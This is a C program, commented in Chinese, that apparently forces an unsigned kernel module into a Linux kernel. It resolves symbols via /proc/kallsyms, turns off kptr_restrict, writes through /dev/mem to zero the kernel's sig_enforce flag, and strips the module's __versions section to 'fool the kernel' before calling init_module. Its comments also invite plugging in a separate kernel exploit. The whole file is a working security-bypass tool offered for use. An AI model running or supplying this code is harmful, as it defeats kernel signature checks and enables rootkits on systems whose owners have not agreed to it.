#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/syscall.h>
#include <elf.h>
#include <errno.h>
#include <sys/mman.h>

// 1. 获取 kallsyms 真实地址
unsigned long get_sym(const char *name) {
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[512], sym[256], type;
    unsigned long addr;
    while (fgets(line, sizeof(line), f)) {
        if (sscanf(line, "%lx %c %255s", &addr, &type, sym) == 3) {
            if (strcmp(sym, name) == 0) { fclose(f); return addr; }
        }
    }
    fclose(f);
    return 0;
}

// 2. 强行关闭内核的强制签名校验（纯血核心！）
void disable_sig_enforce() {
    unsigned long addr = get_sym("sig_enforce");
    if (!addr) {
        printf("[!] Cannot find sig_enforce in kallsyms.\n");
        return;
    }
    
    printf("[*] Target sig_enforce address: 0x%lx\n", addr);
    
    // 【核心接入点】：如果你有 phantom 漏洞，这里应该调用漏洞函数去覆写这个地址。
    // 这里演示利用某些底层映射直接修改，如果失败，你需要换回你自己的 exploit 函数。
    int fd = open("/dev/mem", O_RDWR | O_SYNC);
    if (fd >= 0) {
        void *map = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, addr & ~0xFFF);
        if (map != MAP_FAILED) {
            *(char *)((char *)map + (addr & 0xFFF)) = 0; // 将 sig_enforce 置 0
            munmap(map, 4096);
            close(fd);
            printf("[+] sig_enforce successfully bypassed!\n");
            return;
        }
        close(fd);
    }
    printf("[!] Failed to bypass sig_enforce. You need an exploit to patch kernel memory.\n");
}

// 3. 修复 ELF 头部
static void fix_elf(Elf64_Ehdr *eh, Elf64_Shdr *sh, char *buf) {
    int symtab_idx = -1;
    Elf64_Sym *symtab = NULL;
    char *strtab = NULL;
    int nsyms = 0;

    for (int i = 0; i < eh->e_shnum; i++) {
        if (sh[i].sh_type == SHT_SYMTAB) {
            symtab_idx = i;
            symtab = (Elf64_Sym *)(buf + sh[i].sh_offset);
            nsyms = sh[i].sh_size / sizeof(Elf64_Sym);
        }
    }
    if (symtab) {
        strtab = (char *)(buf + sh[sh[symtab_idx].sh_link].sh_offset);
        for (int i = 1; i < nsyms; i++) {
            if (symtab[i].st_shndx == SHN_UNDEF) {
                unsigned long addr = get_sym(strtab + symtab[i].st_name);
                if (addr) {
                    symtab[i].st_shndx = SHN_ABS;
                    symtab[i].st_value = addr;
                }
            }
        }
    }

    // 清空 __versions 大小，骗过内核
    for (int i = 0; i < eh->e_shnum; i++) {
        char *secname = (char *)buf + sh[eh->e_shstrndx].sh_offset + sh[i].sh_name;
        if (strcmp(secname, "__versions") == 0) {
            sh[i].sh_size = 0;
        }
    }
}

int main(int argc, char **argv) {
    if (argc < 2) return 1;

    int kptr = open("/proc/sys/kernel/kptr_restrict", O_WRONLY);
    if (kptr >= 0) { write(kptr, "0", 1); close(kptr); }

    // 第一步：强关签名校验！
    disable_sig_enforce();

    // 第二步：加载模块
    int fd = open(argv[1], O_RDONLY);
    if (fd < 0) { perror("open"); return 1; }
    off_t size = lseek(fd, 0, SEEK_END);
    lseek(fd, 0, SEEK_SET);
    void *buf = malloc(size);
    read(fd, buf, size);
    close(fd);

    Elf64_Ehdr *eh = (Elf64_Ehdr *)buf;
    Elf64_Shdr *sh = (Elf64_Shdr *)((char *)buf + eh->e_shoff);

    fix_elf(eh, sh, (char *)buf);

    long ret = syscall(__NR_init_module, buf, size, "");
    if (ret < 0) {
        printf("ERROR_CODE:%s\n", strerror(errno));
    } else {
        printf("LOAD_SUCCESS\n");
    }
    free(buf);
    return 0;
}
